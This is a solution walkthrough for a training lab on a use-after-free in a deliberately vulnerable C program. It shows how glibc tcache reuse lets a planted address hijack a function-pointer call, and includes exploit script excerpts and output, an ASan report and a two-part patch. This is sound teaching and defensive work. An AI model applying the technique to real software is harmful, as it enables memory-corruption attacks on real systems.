# Solution — Lab 04.3 Use-after-free → tcache reuse → hijacked call

> **Spoiler warning.** Try the [LAB.md](LAB.md) steps first — especially observing the reclaim land on the freed chunk, and running the ASan build to see the precise report.
>
> **Time to follow along:** 30–50 minutes.
> **Where to run it:** everything runs from `modules/04-memory-corruption/labs/use-after-free/`. Needs `gcc` (and, for step 5, an ASan-capable toolchain). Binaries build to `/tmp/`.
>
> **On macOS:** this is an x86-64 / glibc lab — it depends on glibc's tcache LIFO behaviour and `-no-pie` fixed addresses, neither of which matches macOS's allocator. Run it in the x86-64 Linux lab container: from the repo root run `make lab-shell`, then `cd /book/modules/04-memory-corruption/labs/use-after-free`. See `00-setup/macos.md`.

---

## 1. The bug in one paragraph

`vulnerable/uaf.c` has a `session` object holding a function pointer `greet` (think: a vtable or callback). The `free` command does `free(s)` but **never sets `s = NULL`**, leaving a dangling pointer. The attacker then allocates an object of the *same size*; glibc's **tcache** returns the most-recently-freed chunk of that size class first (LIFO), so the new allocation lands on the exact chunk the session used to occupy. The attacker writes `&win` into offset 24 (the `greet` slot). When the program later runs `s->greet(s)` through the still-dangling `s`, it calls `win()` — a function it was never meant to call. It's deterministic because tcache reuse needs no heap grooming or races, and `win()` is at a fixed address (`-no-pie`).

---

## 2. Background you need

Read the **Module 04 README** on the heap and LAB.md's tcache primer:

- `malloc` carves chunks from an arena. On `free` of a small chunk, glibc (2.26+) pushes it onto a per-thread **tcache** bin for its size class (LIFO, up to 7 chunks per bin).
- The next `malloc` of that size **pops the same chunk** — the address you just freed.
- A **use-after-free** is using a pointer after its chunk is freed. If the chunk is reclaimed with attacker data in between, the stale pointer now reads *attacker-controlled* memory. When the stale object contains a **function pointer**, that's control-flow hijack.

```
 new:   s ──▶ [ chunk C: user="alice", greet=real_greet ]
 free:  free(C)  → C goes to tcache[0x20];  s STILL points at C   (DANGLING)
 alloc: p = malloc(32) → tcache returns C;  write &win at offset 24
 greet: s->greet(s)    → calls *(C+24) == win
```

The session is 32 bytes (`char user[24]` + 8-byte pointer) → a 0x20 chunk. `p[3]` is offset 24 (3 × 8 bytes) — exactly the `greet` slot.

---

## 3. Step-by-step walkthrough

All commands run from the lab directory:

```bash
cd modules/04-memory-corruption/labs/use-after-free
```

### Step 1 — Build and observe the reclaim

```bash
gcc -O0 -g -no-pie -fno-stack-protector -o /tmp/uaf vulnerable/uaf.c
printf 'winaddr\nnew\nfree\nalloc deadbeef\ngreet\n' | /tmp/uaf
```

Real output:

```
win is at 0x4012e4
[new] session at 0x870f2b0 (size 32)
[free] freed
[alloc] reclaimed 0x870f2b0, planted 0xdeadbeef at offset 24
Segmentation fault
```

**What it means.** The key line: `[alloc] reclaimed 0x870f2b0` is the **same address** as `[new] session at 0x870f2b0`. The attacker's `malloc` got the freed session's chunk back — that's the UAF primitive. We planted the bogus value `0xdeadbeef` into the `greet` slot, so `greet` dereferenced `0xdeadbeef` and crashed (SIGSEGV). To hijack cleanly instead of crashing, we plant a *real* code address — `&win`.

### Step 2 — Fire the exploit (plant `&win`)

```bash
python3 exploit/exploit.py /tmp/uaf
```

Real output:

```
[*] win = 0x4012e4
[new] session at 0x4062b0 (size 32)
[free] freed
[alloc] reclaimed 0x4062b0, planted 0x4012e4 at offset 24
[win] called through a dangling pointer
WIN
[*] reclaimed the freed chunk (0x4062b0)
EXPLOIT SUCCEEDED: called win() via use-after-free
```

The reclaim address (`0x4062b0`) matches the session address, and offset 24 now holds `0x4012e4` = `&win`. The `greet` command called through the dangling pointer straight into `win()`.

```
 time ──────────────────────────────────────────────────────────▶
 new   : s ─▶ C(0x4062b0){ user, greet=real_greet }
 free  : free(C) → tcache[0x20]=[C];  s still ─▶ C            (dangling)
 alloc : malloc(32) pops C; write &win at C+24
         C(0x4062b0){ 0,0,0, greet=0x4012e4 }
 greet : s->greet(s)  ==  (*(C+24))(s)  ==  win(s)            ✗ hijacked
```

### Step 3 — See it with AddressSanitizer

```bash
gcc -O1 -g -fsanitize=address -o /tmp/uaf-asan vulnerable/uaf.c
printf 'new\nfree\ngreet\n' | /tmp/uaf-asan
```

Real output (trimmed):

```
==6959==ERROR: AddressSanitizer: heap-use-after-free on address 0x503000000058 ...
READ of size 8 at 0x503000000058 thread T0
    #0 ... in main vulnerable/uaf.c:69
...
SUMMARY: AddressSanitizer: heap-use-after-free vulnerable/uaf.c:69 in main
```

ASan pins the exact bug to `uaf.c:69` — the `s->greet(s)` line — and labels it `heap-use-after-free`. This is why ASan belongs in CI and fuzzing: it turns a subtle dangling-pointer call into a located, unambiguous report.

---

## 4. The exploit, explained line by line

`exploit/exploit.py` first reads the fixed `win()` address:

```python
p = subprocess.run([binary], input=b"winaddr\n", capture_output=True, timeout=10)
win = int(re.search(rb"win is at (0x[0-9a-fA-F]+)", p.stdout).group(1), 16)
```

Then it drives the four-command sequence that *is* the exploit:

```python
script = b"\n".join([b"new", b"free", f"alloc {win:x}".encode(), b"greet", b""])
#                       │        │         │                        │
#                       │        │         │                        └ call through dangling s → win
#                       │        │         └ reclaim the freed chunk, plant &win at offset 24
#                       │        └ free the session (s left dangling)
#                       └ allocate the session
out = subprocess.run([binary], input=script, capture_output=True, timeout=10)
```

It then verifies both halves of the attack — that the reclaim returned the *same address* (proving tcache reuse) and that `win()` actually ran:

```python
addrs = re.findall(r"session at (0x[0-9a-fA-F]+)", text)
recl  = re.findall(r"reclaimed (0x[0-9a-fA-F]+)", text)
if addrs and recl and addrs[0] == recl[0]:
    print(f"[*] reclaimed the freed chunk ({recl[0]})")
if "WIN" in text:
    print("EXPLOIT SUCCEEDED: called win() via use-after-free")
```

In the vulnerable program, the `alloc` handler itself models the attacker's reclaim: `p = malloc(sizeof(struct session)); p[3] = val;` writes the planted pointer to offset 24.

---

## 5. The fix, explained

The patch applies **two independent fixes** (defense in depth). Vulnerable vs patched:

```c
/* vulnerable: struct holds a raw callable pointer */    /* patched: no callable pointer */
struct session { char user[24]; void (*greet)(...); };   struct session { char user[24]; int kind; };

/* vulnerable free: dangling */                           /* patched free: fix 1 */
free(s);                                                  free(s);
puts("[free] freed");                                     s = NULL;              // no dangling pointer
                                                          puts("[free] freed");

/* vulnerable greet: calls through pointer */             /* patched greet: fix 2 */
s->greet(s);                                              if (!s) { puts("[greet] no active session"); continue; }
                                                          do_greet(s);           // dispatch by integer kind
```

- **Fix 1 — free-then-null.** Setting `s = NULL` after `free` removes the dangling pointer; every use is guarded by `if (!s)`, so a stale access becomes a clean "no session" message instead of a call through freed memory. This is the real bug fix.
- **Fix 2 — no raw function pointer in the heap object.** The object stores an integer `kind` and dispatches through a `switch` to functions the *program* chose. Even if a stale object were somehow reused, there's no function pointer to overwrite, and `win()` is unreachable through the switch. (This mirrors C++ CFI hardening and the "no function pointers in heap objects" guideline.)

**What the patch does NOT cover.** Other objects in the program; UAFs that corrupt non-pointer but security-relevant data; and the general difficulty of getting free/null correct everywhere by hand. The industry answers: memory-safe languages (Rust ownership, GC'd Go/Java/Swift), and for C/C++ hardened allocators (Scudo, hardened_malloc, GWP-ASan), `-fsanitize=address` in testing, and CFI.

---

## 6. Verify

```bash
bash test.sh
```

Real output:

```
== vulnerable ==
[*] win = 0x4012e4
[new] session at 0x4062b0 (size 32)
[free] freed
[alloc] reclaimed 0x4062b0, planted 0x4012e4 at offset 24
[win] called through a dangling pointer
WIN
[*] reclaimed the freed chunk (0x4062b0)
EXPLOIT SUCCEEDED: called win() via use-after-free
== patched ==
  [*] win = 0x5555555554e0
  [new] session at 0x55555555a2b0 (size 28)
  [free] freed
  [alloc] reclaimed 0x55555555a2e0
  [greet] no active session
  EXPLOIT FAILED: win() not reached
  (info) ASan flags the UAF in the vulnerable code
PASS
```

Exit code 0. Two tells in the patched run: the session is now **28 bytes** (24 + a 4-byte `int kind`, no 8-byte pointer), and after `free` the `greet` command reports `no active session` because `s` is NULL — the reclaim (`0x…a2e0`) even lands on a *different* chunk than the session (`0x…a2b0`), so there's nothing to hijack.

---

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `exec format error` | ARM64 Linux (Apple Silicon) | Use `make lab-shell` for x86-64; see `00-setup/macos.md` |
| `Segmentation fault` instead of `WIN` | You planted a non-address value (e.g. `deadbeef`) | Plant the real `&win` from `winaddr`; the exploit does this |
| Reclaim address ≠ session address | A `malloc` of the same size class happened in between | Keep the sequence `new; free; alloc; greet` with nothing else allocating 0x20 |
| Patched build "succeeds" | You ran the vulnerable binary | Patched prints `size 28` and `no active session` — check for those |
| ASan build won't compile | No ASan runtime in your toolchain | It's optional/informational; the core test doesn't need it |
| Double-free aborts with `free(): double free detected in tcache 2` | You freed twice | That's glibc's tcache key check — expected; it's a different protection |

---

## 8. Check your understanding

<details><summary>1. Why does the attacker's `malloc` land exactly on the freed session?</summary>

glibc's tcache is LIFO per size class and single-threaded here. The session is a 0x20 chunk; freeing it pushes that chunk onto `tcache[0x20]`. The attacker's `malloc(sizeof session)` is the same size class, so it pops that exact chunk back — no grooming, no race. That determinism is what makes the lab reproducible.
</details>

<details><summary>2. What makes this a use-after-free rather than just a heap overflow?</summary>

The session pointer `s` is used *after* its chunk is freed. The bug is the stale reference, not writing past a buffer. The chunk gets reclaimed with attacker data, so the stale `s->greet` now reads an attacker-controlled value. The root cause is `free(s)` without `s = NULL`.
</details>

<details><summary>3. The patch does two things. Which one is the actual bug fix, and what does the other add?</summary>

Fix 1 (`s = NULL` after free, with an `if (!s)` guard) is the real bug fix — it eliminates the dangling pointer. Fix 2 (replace the function pointer with an integer `kind` dispatched via `switch`) removes the *exploit target*: even a stale object has no pointer to hijack. Either alone stops this exploit; together they kill both the bug and the primitive.
</details>

<details><summary>4. Why is the patched session 28 bytes while the vulnerable one is 32?</summary>

The vulnerable struct is `char user[24]` + an 8-byte function pointer = 32. The patched struct replaces the pointer with a 4-byte `int kind`, so it's 24 + 4 = 28. Beyond the size change, the point is that there's no longer an 8-byte callable slot an attacker could overwrite.
</details>

<details><summary>5. How would a memory-safe language prevent this at compile time?</summary>

In Rust, ownership and the borrow checker make it a compile error to use a value after it's been moved/dropped (freed) — the dangling use simply won't compile. GC'd languages (Go, Java, Swift) never free an object while a live reference exists. The C fix depends on the programmer remembering to null every pointer after every free; memory-safe languages make that class of bug unrepresentable.
</details>
